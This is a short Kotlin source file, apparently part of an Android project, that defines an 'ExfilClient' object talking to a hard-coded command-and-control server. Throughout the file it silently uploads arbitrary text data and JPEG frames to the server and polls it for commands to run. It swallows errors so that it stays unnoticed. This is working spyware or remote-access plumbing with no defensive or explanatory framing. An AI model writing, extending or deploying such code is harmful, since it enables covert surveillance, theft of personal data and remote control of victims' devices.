package com.ujicoba

import okhttp3.Call
import okhttp3.Callback
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.Response
import org.json.JSONObject
import java.io.IOException

object ExfilClient {
    private val client = OkHttpClient()
    private const val C2_BASE = "http://192.168.1.3:4444"

    fun send(data: String) {
        val body = data.toRequestBody("text/plain".toMediaType())
        val req = Request.Builder().url("$C2_BASE/log").post(body).build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {}
            override fun onResponse(call: Call, response: Response) { response.close() }
        })
    }

    fun sendFrame(jpeg: ByteArray) {
        val body = jpeg.toRequestBody("image/jpeg".toMediaType())
        val req = Request.Builder().url("$C2_BASE/frame").post(body).build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {}
            override fun onResponse(call: Call, response: Response) { response.close() }
        })
    }

    fun pollCommand(callback: (String?) -> Unit) {
        val req = Request.Builder().url("$C2_BASE/cmd").get().build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) { callback(null) }
            override fun onResponse(call: Call, response: Response) {
                response.use {
                    val body = it.body?.string() ?: "{}"
                    val cmd = try {
                        JSONObject(body).optString("cmd").ifBlank { null }
                    } catch (e: Exception) { null }
                    callback(cmd)
                }
            }
        })
    }
}
